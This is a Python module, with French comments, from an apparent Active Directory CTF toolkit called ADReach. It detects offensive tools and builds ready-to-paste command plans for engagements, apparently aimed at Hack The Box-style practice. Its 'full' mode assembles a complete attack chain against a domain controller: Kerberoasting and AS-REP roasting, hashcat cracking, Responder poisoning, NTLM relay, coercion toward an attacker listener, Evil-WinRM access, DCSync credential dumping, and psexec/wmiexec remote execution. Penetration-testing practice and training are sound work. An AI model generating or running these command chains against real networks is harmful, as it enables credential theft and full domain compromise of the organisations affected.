"""Unified CTF toolkit layer for ADReach.

ADReach keeps its native collector / graph / attack modules, and this module
wires the usual Active Directory CTF toolchain around them: tool discovery,
BloodHound import, and ready-to-run command plans.  Nothing is executed
here; every command is a plain argv list that the operator can copy or
inspect.
"""
from __future__ import annotations

import json
import os
import re
import shlex
import shutil
import sys
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any

PASSWORD_PLACEHOLDER = "__ADREACH_PASSWORD__"

AD_PORTS = "53,88,135,139,389,445,464,593,636,3268,3269,5985,5986,9389"


# ---------------------------------------------------------------------------
# Tool catalog / detection
# ---------------------------------------------------------------------------

@dataclass(frozen=True)
class ToolSpec:
    key: str
    label: str
    kind: str
    binaries: tuple[str, ...]
    purpose: str
    install: str = ""


TOOL_CATALOG: tuple[ToolSpec, ...] = (
    ToolSpec("nmap", "Nmap", "recon", ("nmap",),
             "Découverte des ports AD (Kerberos, LDAP, SMB, WinRM, RDP).",
             "apt install nmap"),
    ToolSpec("nxc", "NetExec / CrackMapExec", "recon",
             ("nxc", "netexec", "crackmapexec"),
             "Énumération et attaques SMB / LDAP / WinRM.",
             "pipx install netexec"),
    ToolSpec("bloodhound-python", "BloodHound.py", "collector", ("bloodhound-python",),
             "Collecteur Python vers BloodHound (JSON/ZIP).", "pipx install bloodhound"),
    ToolSpec("kerbrute", "Kerbrute", "kerberos", ("kerbrute",),
             "Énumération d'utilisateurs et password spraying Kerberos.",
             "go install github.com/ropnop/kerbrute@latest"),
    ToolSpec("responder", "Responder", "relay", ("responder",),
             "Empoisonnement LLMNR / NBT-NS / mDNS pour capturer des hashes.",
             "apt install responder"),
    ToolSpec("certipy", "Certipy", "adcs", ("certipy", "certipy-ad"),
             "Énumération et attaques ADCS (ESC1–ESC8, PKINIT).",
             "pipx install certipy-ad"),
    ToolSpec("hashcat", "Hashcat", "crack", ("hashcat",),
             "Cassage hors ligne (13100 TGS-REP, 18200 AS-REP, 1000 NTLM).",
             "apt install hashcat"),
    ToolSpec("evil-winrm", "Evil-WinRM", "exec", ("evil-winrm",),
             "Accès WinRM avec mot de passe ou hash NTLM.", "gem install evil-winrm"),
    ToolSpec("rpcclient", "rpcclient", "recon", ("rpcclient",),
             "Énumération RPC/SAMR (utilisateurs, groupes, partages).",
             "apt install smbclient"),
    ToolSpec("smbclient", "smbclient", "recon", ("smbclient",),
             "Partages SMB et téléchargement de fichiers.", "apt install smbclient"),
    ToolSpec("ldapsearch", "ldapsearch", "recon", ("ldapsearch",),
             "Requêtes LDAP brutes (rootDSE, naming contexts, objets).",
             "apt install ldap-utils"),
    ToolSpec("xfreerdp", "xfreerdp", "exec", ("xfreerdp", "xfreerdp3"),
             "Session RDP (Pass-the-Hash avec /pth).", "apt install freerdp2-x11"),
    ToolSpec("pwsh", "PowerShell", "windows", ("pwsh",),
             "Exécution de scripts PowerShell (PowerView, SharpHound).",
             "apt install powershell"),
)

# Impacket scripts shipped inside the ADReach virtualenv (or on PATH).
IMPacket_SCRIPTS: tuple[tuple[str, str], ...] = (
    ("impacket-secretsdump", "secretsdump.py"),
    ("impacket-getuserspns", "GetUserSPNs.py"),
    ("impacket-getnpusers", "GetNPUsers.py"),
    ("impacket-gettgt", "getTGT.py"),
    ("impacket-ntlmrelayx", "ntlmrelayx.py"),
    ("impacket-psexec", "psexec.py"),
    ("impacket-wmiexec", "wmiexec.py"),
    ("impacket-ticketer", "ticketer.py"),
    ("impacket-finddelegation", "findDelegation.py"),
    ("impacket-samrdump", "samrdump.py"),
    ("impacket-rpcdump", "rpcdump.py"),
    ("impacket-services", "services.py"),
    ("impacket-goldenpac", "goldenPac.py"),
    ("impacket-raisechild", "raiseChild.py"),
)

# HTB Academy Linux toolbox -> where ADReach / the kit stands.
TOOLBOX_COVERAGE: tuple[tuple[str, str], ...] = (
    ("BloodHound.py / SharpHound", "bloodhound-python (kit) → adreach import (zip/dossier) → paths/export"),
    ("BloodHound GUI", "graphe natif ADReach + export BloodHound-compatible (adreach export)"),
    ("Impacket Toolkit", "venv : secretsdump, GetUserSPNs, GetNPUsers, getTGT, ntlmrelayx, psexec, wmiexec, ticketer…"),
    ("Kerbrute", "kerbrute userenum (plan kit) + adreach roast (AS-REP / kerberoast / ciblé)"),
    ("Responder / Pretender", "responder + ntlmrelayx (plan kit) + adreach coerce natif"),
    ("CrackMapExec / NetExec", "nxc smb/ldap/winrm (plan kit) + adreach collect/paths natifs"),
    ("Certipy", "adreach adcs (ESC1–ESC8) + certipy find/req (plan kit si installé)"),
    ("PKINITtools", "adreach adcs / kerberos + getTGT.py / ticketer.py (plan kit)"),
    ("Hashcat", "adreach roast → hashcat -m 13100/18200/1000 (plan kit)"),
    ("Evil-WinRM", "evil-winrm mot de passe ou hash NTLM (plan kit)"),
    ("Rubeus", "adreach roast + impacket getTGT/ticketer (plan kit)"),
    ("Certify", "adreach adcs (équivalent natif ESC1–ESC8)"),
    ("PowerView", "adreach collect + paths + export BloodHound"),
    ("Mimikatz", "adreach dcsync + secretsdump.py (plan kit)"),
    ("PingCastle", "couverture partielle : adreach adcs + dcsync + paths"),
    ("AzureHound", "hors périmètre (on-prem AD uniquement)"),
)


@dataclass
class ToolStatus:
    key: str
    label: str
    kind: str
    purpose: str
    binary: str
    path: str | None
    available: bool
    source: str
    install: str = ""

    def to_dict(self) -> dict[str, Any]:
        return {
            "key": self.key,
            "label": self.label,
            "kind": self.kind,
            "purpose": self.purpose,
            "binary": self.binary,
            "path": self.path,
            "available": self.available,
            "source": self.source,
            "install": self.install,
        }


def _venv_bin() -> Path:
    # sys.executable may be a symlink into the base interpreter; sys.prefix
    # keeps the actual environment root (the venv when running from one).
    candidate = Path(sys.prefix) / ("Scripts" if os.name == "nt" else "bin")
    if candidate.is_dir():
        return candidate
    return Path(sys.executable).parent


def _locate(binaries: tuple[str, ...]) -> tuple[str | None, str | None]:
    """Return (path, source) for the first available binary."""
    venv_bin = _venv_bin()
    for name in binaries:
        found = shutil.which(name)
        if found:
            source = "venv" if Path(found).resolve().parent == venv_bin else "system"
            return found, source
        candidate = venv_bin / name
        if candidate.is_file() and os.access(candidate, os.X_OK):
            return str(candidate), "venv"
    return None, None


def detect_tools() -> dict[str, ToolStatus]:
    """Discover every external tool without executing anything."""
    statuses: dict[str, ToolStatus] = {}
    for spec in TOOL_CATALOG:
        path, source = _locate(spec.binaries)
        statuses[spec.key] = ToolStatus(
            key=spec.key,
            label=spec.label,
            kind=spec.kind,
            purpose=spec.purpose,
            binary=spec.binaries[0],
            path=path,
            available=path is not None,
            source=source or "missing",
            install=spec.install,
        )
    for key, script in IMPacket_SCRIPTS:
        path, source = _locate((script,))
        statuses[key] = ToolStatus(
            key=key,
            label=f"Impacket · {script}",
            kind="impacket",
            purpose="Script Impacket (fourni avec la dépendance impacket).",
            binary=script,
            path=path,
            available=path is not None,
            source=source or "missing",
            install="pip install impacket",
        )
    return statuses


def _binary(status: ToolStatus | None, fallback: str) -> str:
    if status and status.available and status.path:
        return status.path
    return fallback


def format_tools_json(statuses: dict[str, ToolStatus]) -> str:
    payload = {
        "tools": [status.to_dict() for status in statuses.values()],
        "coverage": [{"htb_tool": name, "adreach": coverage}
                     for name, coverage in TOOLBOX_COVERAGE],
    }
    return json.dumps(payload, indent=2, ensure_ascii=False)


def format_tools_human(statuses: dict[str, ToolStatus]) -> str:
    sections = (
        ("recon", "Reconnaissance réseau / SMB / LDAP"),
        ("collector", "Collecte BloodHound"),
        ("kerberos", "Kerberos"),
        ("adcs", "ADCS"),
        ("relay", "Relais / empoisonnement"),
        ("crack", "Cassage hors ligne"),
        ("exec", "Exécution distante"),
        ("windows", "Outils Windows"),
        ("impacket", "Impacket (venv ADReach)"),
    )
    lines = [f"ADReach toolkit — {sum(1 for s in statuses.values() if s.available)}"
             f"/{len(statuses)} outils détectés", ""]
    for kind, title in sections:
        items = [s for s in statuses.values() if s.kind == kind]
        if not items:
            continue
        lines.append(f"{title}")
        for status in items:
            mark = "✓" if status.available else "✗"
            where = status.path if status.available else status.install
            lines.append(f"  {mark} {status.label:<28} {where}")
            if not status.available:
                lines.append(f"      ↳ {status.purpose}")
        lines.append("")
    lines.append("Couverture boîte à outils AD (HTB) → ADReach / kit")
    for name, coverage in TOOLBOX_COVERAGE:
        lines.append(f"  • {name:<28} {coverage}")
    return "\n".join(lines).rstrip()


# ---------------------------------------------------------------------------
# CTF plan
# ---------------------------------------------------------------------------

@dataclass
class CtfContext:
    target: str
    domain: str
    username: str
    password: str | None = None
    ntlm_hash: str | None = None
    dc: str | None = None
    base_dn: str | None = None
    mode: str = "recon"
    users_file: str = "users.txt"
    wordlist: str = "rockyou.txt"
    listener: str = ""
    interface: str = "tun0"

    def __post_init__(self) -> None:
        self.domain = self.domain.strip().lower()
        self.target = self.target.strip()
        self.dc = (self.dc or self.target).strip()
        if not self.base_dn:
            self.base_dn = domain_to_base_dn(self.domain)


@dataclass
class PlanStep:
    phase: str
    key: str
    title: str
    argv: list[str]
    available: bool
    tool_path: str | None = None
    note: str = ""
    alternatives: list[list[str]] = field(default_factory=list)

    def command(self) -> str:
        return render_command(self.argv)

    def to_dict(self) -> dict[str, Any]:
        return {
            "phase": self.phase,
            "key": self.key,
            "title": self.title,
            "command": self.command(),
            "argv": self.argv,
            "available": self.available,
            "tool_path": self.tool_path,
            "note": self.note,
            "alternatives": [render_command(argv) for argv in self.alternatives],
        }


@dataclass
class CtfPlan:
    context: CtfContext
    steps: list[PlanStep]
    missing: list[str]

    def to_dict(self) -> dict[str, Any]:
        ctx = self.context
        return {
            "target": ctx.target,
            "dc": ctx.dc,
            "domain": ctx.domain,
            "username": ctx.username,
            "base_dn": ctx.base_dn,
            "mode": ctx.mode,
            "steps": [step.to_dict() for step in self.steps],
            "missing_tools": self.missing,
        }

    def to_json(self) -> str:
        return json.dumps(self.to_dict(), indent=2, ensure_ascii=False)


def domain_to_base_dn(domain: str) -> str:
    parts = [part for part in domain.strip().strip(".").split(".") if part]
    return ",".join(f"DC={part}" for part in parts)


def render_command(argv: list[str]) -> str:
    """Render an argv as a copy-pasteable shell command."""
    rendered: list[str] = []
    for token in argv:
        if token == PASSWORD_PLACEHOLDER:
            rendered.append('"$ADREACH_PASSWORD"')
            continue
        if PASSWORD_PLACEHOLDER in token:
            pieces = token.split(PASSWORD_PLACEHOLDER)
            out = shlex.quote(pieces[0])
            for piece in pieces[1:]:
                out += '"$ADREACH_PASSWORD"'
                if piece:
                    out += shlex.quote(piece)
            rendered.append(out)
            continue
        rendered.append(shlex.quote(token))
    return " ".join(rendered)


def _auth_password(ctx: CtfContext) -> str:
    return ctx.password or PASSWORD_PLACEHOLDER


def _nxc_auth(ctx: CtfContext) -> list[str]:
    args = ["-u", ctx.username]
    if ctx.ntlm_hash:
        args += ["-H", ctx.ntlm_hash]
    else:
        args += ["-p", _auth_password(ctx)]
    return args + ["-d", ctx.domain]


def _impacket_cred(ctx: CtfContext) -> tuple[str, list[str]]:
    """Return (domain/user[:password], extra argv) for Impacket scripts."""
    if ctx.ntlm_hash:
        hashes = ctx.ntlm_hash if ":" in ctx.ntlm_hash else f":{ctx.ntlm_hash}"
        return f"{ctx.domain}/{ctx.username}", ["-hashes", hashes]
    return f"{ctx.domain}/{ctx.username}:{_auth_password(ctx)}", []


def _cred_at_target(ctx: CtfContext, target: str) -> tuple[str, list[str]]:
    cred, extra = _impacket_cred(ctx)
    if ctx.ntlm_hash:
        return f"{cred}@{target}", extra
    return f"{cred}@{target}", extra


def _add(steps: list[PlanStep], missing: list[str], statuses: dict[str, ToolStatus],
         phase: str, key: str, title: str, argv: list[str], primary_key: str,
         *, note: str = "", alternatives: list[list[str]] | None = None) -> None:
    status = statuses.get(primary_key)
    available = bool(status and status.available)
    if not available and primary_key not in missing:
        missing.append(primary_key)
    steps.append(PlanStep(
        phase=phase,
        key=key,
        title=title,
        argv=argv,
        available=available,
        tool_path=status.path if status else None,
        note=note,
        alternatives=alternatives or [],
    ))


def build_ctf_plan(ctx: CtfContext, statuses: dict[str, ToolStatus] | None = None) -> CtfPlan:
    """Build the ordered recon / attack commands for a CTF engagement."""
    statuses = statuses or detect_tools()
    steps: list[PlanStep] = []
    missing: list[str] = []

    def bin_for(key: str, fallback: str) -> str:
        return _binary(statuses.get(key), fallback)

    dc = ctx.dc or ctx.target
    base_dn = ctx.base_dn or domain_to_base_dn(ctx.domain)
    nxc_bin = bin_for("nxc", "nxc")
    nmap_bin = bin_for("nmap", "nmap")
    bh_bin = bin_for("bloodhound-python", "bloodhound-python")
    kerb_bin = bin_for("kerbrute", "kerbrute")
    ldap_bin = bin_for("ldapsearch", "ldapsearch")
    sd_bin = bin_for("impacket-secretsdump", "secretsdump.py")
    guspn_bin = bin_for("impacket-getuserspns", "GetUserSPNs.py")
    gnpu_bin = bin_for("impacket-getnpusers", "GetNPUsers.py")
    ntlmrelay_bin = bin_for("impacket-ntlmrelayx", "ntlmrelayx.py")
    psexec_bin = bin_for("impacket-psexec", "psexec.py")
    wmiexec_bin = bin_for("impacket-wmiexec", "wmiexec.py")
    certipy_bin = bin_for("certipy", "certipy")
    hashcat_bin = bin_for("hashcat", "hashcat")
    winrm_bin = bin_for("evil-winrm", "evil-winrm")
    responder_bin = bin_for("responder", "responder")

    # -- reconnaissance ----------------------------------------------------
    _add(steps, missing, statuses, "recon", "nmap-ports", "Ports AD",
         [nmap_bin, "-Pn", "-sV", "-p", AD_PORTS, ctx.target], "nmap")

    _add(steps, missing, statuses, "recon", "nxc-smb", "SMB / partages / password policy",
         [nxc_bin, "smb", dc, *_nxc_auth(ctx), "--shares", "--users", "--groups", "--pass-pol"],
         "nxc", note="Remplacer nxc par crackmapexec si NetExec est absent.")

    _add(steps, missing, statuses, "recon", "nxc-ldap", "LDAP : utilisateurs, groupes, ordinateurs, policy",
         [nxc_bin, "ldap", dc, *_nxc_auth(ctx), "--users", "--groups", "--computers", "--pass-pol"],
         "nxc")

    _add(steps, missing, statuses, "recon", "nxc-winrm", "WinRM : accès initial",
         [nxc_bin, "winrm", dc, *_nxc_auth(ctx)], "nxc")

    _add(steps, missing, statuses, "recon", "rpcclient", "Énumération RPC (sans hash)",
         [bin_for("rpcclient", "rpcclient"), "-U", f"{ctx.domain}\\{ctx.username}%{_auth_password(ctx)}", dc],
         "rpcclient",
         note="rpcclient ne gère pas Pass-the-Hash ; utiliser un mot de passe.")

    _add(steps, missing, statuses, "recon", "ldapsearch", "Requête LDAP directe (rootDSE / base DN)",
         [ldap_bin, "-x", "-H", f"ldap://{dc}", "-D", f"{ctx.username}@{ctx.domain}",
          "-w", _auth_password(ctx), "-b", base_dn, "-s", "base", "(objectClass=*)"],
         "ldapsearch")

    bh_args = [bh_bin, "-d", ctx.domain, "-u", ctx.username]
    if ctx.ntlm_hash:
        hashes = ctx.ntlm_hash if ":" in ctx.ntlm_hash else f":{ctx.ntlm_hash}"
        bh_args += ["--hashes", hashes]
    else:
        bh_args += ["-p", _auth_password(ctx)]
    bh_args += ["-ns", dc, "-dc", dc, "-c", "All", "--zip",
                "-op", f"adreach_{ctx.domain.replace('.', '_')}"]
    _add(steps, missing, statuses, "recon", "bloodhound", "Collecte BloodHound.py (JSON + ZIP)",
         bh_args, "bloodhound-python",
         note="Importer ensuite : adreach import --input <fichier>.zip -o adreach-data.json")

    _add(steps, missing, statuses, "recon", "import-bh", "Importer le ZIP BloodHound dans ADReach",
         ["adreach", "import", "--input", "bloodhound.zip", "-o", "adreach-data.json"],
         "bloodhound-python",
         note="Remplacer bloodhound.zip par le fichier produit par bloodhound-python.")

    _add(steps, missing, statuses, "recon", "native-collect", "Collecte native ADReach (ldap3, lecture seule)",
         ["adreach", "collect", "--server", f"ldaps://{dc}", "--base-dn", base_dn,
          "--username", ctx.username, "--output", "adreach-data.json"],
         "bloodhound-python",
         note="Mot de passe via ADREACH_PASSWORD (ou --password).")

    _add(steps, missing, statuses, "recon", "kerbrute", "Énumération d'utilisateurs Kerberos",
         [kerb_bin, "userenum", "--dc", dc, "-d", ctx.domain, ctx.users_file],
         "kerbrute",
         note=f"Fournir une wordlist d'utilisateurs dans {ctx.users_file}.")

    _add(steps, missing, statuses, "paths", "paths", "Chemins d'escalade (natif ADReach)",
         ["adreach", "paths", "--input", "adreach-data.json", "--from", ctx.username,
          "--max-depth", "6", "--format", "human"],
         "bloodhound-python",
         note="Importer le ZIP BloodHound puis lancer paths (ou passer le .zip directement).")

    if ctx.mode != "full":
        return CtfPlan(context=ctx, steps=steps, missing=missing)

    # -- attack chain ------------------------------------------------------
    cred, impacket_extra = _impacket_cred(ctx)
    cred_target, _extra = _cred_at_target(ctx, dc)

    roast_argv = [guspn_bin, cred, "-dc-ip", dc, *impacket_extra,
                  "-request", "-outputfile", "kerberoast.txt"]
    _add(steps, missing, statuses, "attack", "kerberoast", "Kerberoast (TGS-REP)",
         roast_argv, "impacket-getuserspns",
         alternatives=[[
             "adreach", "roast", "--mode", "kerberoast", "--server", f"ldaps://{dc}",
             "--base-dn", base_dn, "--username", ctx.username,
         ]],
         note="Alternative native : adreach roast (mêmes hashes, sans GetUserSPNs).")

    _add(steps, missing, statuses, "attack", "asreproast", "AS-REP roast (comptes sans pré-auth)",
         [gnpu_bin, f"{ctx.domain}/", "-usersfile", ctx.users_file, "-no-pass",
          "-dc-ip", dc, "-format", "hashcat", "-outputfile", "asrep.txt"],
         "impacket-getnpusers",
         alternatives=[[
             "adreach", "roast", "--mode", "asreproast", "--server", f"ldaps://{dc}",
             "--base-dn", base_dn, "--username", ctx.username,
         ],
             [nxc_bin, "ldap", dc, *_nxc_auth(ctx), "--asreproast", "asrep.txt"]],
         note="Aucun identifiant requis pour l'AS-REP roast.")

    _add(steps, missing, statuses, "attack", "nxc-roast", "Roast groupé via NetExec",
         [nxc_bin, "ldap", dc, *_nxc_auth(ctx), "--kerberoasting", "kerberoast.txt",
          "--asreproast", "asrep.txt"], "nxc")

    _add(steps, missing, statuses, "attack", "adcs", "ADCS : audit ESC1–ESC8",
         [certipy_bin, "find", "-u", f"{ctx.username}@{ctx.domain}",
          *(["-p", _auth_password(ctx)] if not ctx.ntlm_hash else ["-hashes", ctx.ntlm_hash]),
          "-dc-ip", dc, "-vulnerable", "-stdout"],
         "certipy",
         alternatives=[[
             "adreach", "adcs", "--server", f"ldaps://{dc}", "--base-dn", base_dn,
             "--username", ctx.username,
         ]],
         note="Alternative native : adreach adcs. Installer certipy-ad si absent.")

    _add(steps, missing, statuses, "attack", "hashcat-tgs", "Cassage TGS-REP (hashcat 13100)",
         [hashcat_bin, "-m", "13100", "kerberoast.txt", ctx.wordlist],
         "hashcat", note="Hashtopolis / john : mode 13100 équivalent.")

    _add(steps, missing, statuses, "attack", "hashcat-asrep", "Cassage AS-REP (hashcat 18200)",
         [hashcat_bin, "-m", "18200", "asrep.txt", ctx.wordlist], "hashcat")

    relay_note = "Renseigner --listener <IP attaquant> pour la coercition native."
    if ctx.listener:
        relay_note = f"Écouter sur {ctx.listener} (interface {ctx.interface})."
    _add(steps, missing, statuses, "attack", "responder", "Responder (écoute LLMNR/NBT-NS/mDNS)",
         [responder_bin, "-I", ctx.interface, "-wv"], "responder", note=relay_note)

    _add(steps, missing, statuses, "attack", "relay", "Relais NTLM (ntlmrelayx)",
         [ntlmrelay_bin, "-tf", "targets.txt", "-smb2support"], "impacket-ntlmrelayx",
         note="Alimenter targets.txt avec les hôtes SMB sans signature.")

    _add(steps, missing, statuses, "attack", "coerce", "Coercition d'authentification (natif)",
         ["adreach", "coerce", "--target", ctx.target,
          "--listener", ctx.listener or "LISTENER_IP", "--method", "all"],
         "impacket-ntlmrelayx",
         note="Remplacer LISTENER_IP par l'adresse de l'attaquant.")

    winrm_argv = [winrm_bin, "-i", dc, "-u", ctx.username]
    if ctx.ntlm_hash:
        winrm_argv += ["-H", ctx.ntlm_hash]
    else:
        winrm_argv += ["-p", _auth_password(ctx)]
    _add(steps, missing, statuses, "attack", "winrm", "WinRM (Evil-WinRM)",
         winrm_argv, "evil-winrm", note="Nécessite un compte membre de Remote Management Users.")

    _add(steps, missing, statuses, "attack", "secretsdump", "DCSync / secretsdump",
         [sd_bin, cred_target, *impacket_extra, "-just-dc-ntlm", "-outputfile", "dcsync.txt"],
         "impacket-secretsdump",
         alternatives=[[
             "adreach", "dcsync", "--server", f"ldaps://{dc}", "--base-dn", base_dn,
             "--username", ctx.username,
         ]],
         note="Après compromission d'un compte disposant des droits DCSync.")

    for key, binary, title in (
        ("psexec", psexec_bin, "Exécution SMB (psexec.py)"),
        ("wmiexec", wmiexec_bin, "Exécution WMI (wmiexec.py)"),
    ):
        _add(steps, missing, statuses, "attack", key, title,
             [binary, cred_target, *impacket_extra], f"impacket-{key}",
             note="Nécessite des droits administrateur local sur la cible.")

    return CtfPlan(context=ctx, steps=steps, missing=missing)


def format_plan_human(plan: CtfPlan) -> str:
    ctx = plan.context
    lines = [
        f"ADReach CTF plan — mode {ctx.mode}",
        f"  cible   : {ctx.target} (DC {ctx.dc})",
        f"  domaine : {ctx.domain} · base DN {ctx.base_dn}",
        f"  compte  : {ctx.username}"
        + (" · hash NTLM" if ctx.ntlm_hash else (" · mot de passe fourni" if ctx.password else " · mot de passe via $ADREACH_PASSWORD")),
        "",
    ]
    phase_titles = {"recon": "Reconnaissance", "paths": "Analyse", "attack": "Chaîne d'attaque"}
    current = None
    index = 0
    for step in plan.steps:
        if step.phase != current:
            current = step.phase
            lines.append(f"[{phase_titles.get(current, current)}]")
        index += 1
        mark = "✓" if step.available else "✗"
        lines.append(f"  {index:>2}. {mark} {step.title}")
        lines.append(f"      $ {step.command()}")
        if not step.available:
            lines.append(f"      outil absent — installer : {step.note or 'voir adreach tools'}")
        elif step.note:
            lines.append(f"      note : {step.note}")
        for alt in step.alternatives:
            lines.append(f"      alternative native/outil : {render_command(alt)}")
    if plan.missing:
        lines.append("")
        lines.append("Outils manquants : " + ", ".join(plan.missing))
    return "\n".join(lines).rstrip()


def parse_plan_args(args: Any) -> CtfContext:
    password = args.password or os.environ.get("ADREACH_PASSWORD")
    return CtfContext(
        target=args.target,
        domain=args.domain,
        username=args.username,
        password=password,
        ntlm_hash=args.hash or None,
        dc=args.dc or None,
        base_dn=args.base_dn or None,
        mode=args.mode,
        users_file=args.users_file,
        wordlist=args.wordlist,
        listener=args.listener or "",
        interface=args.interface or "tun0",
    )
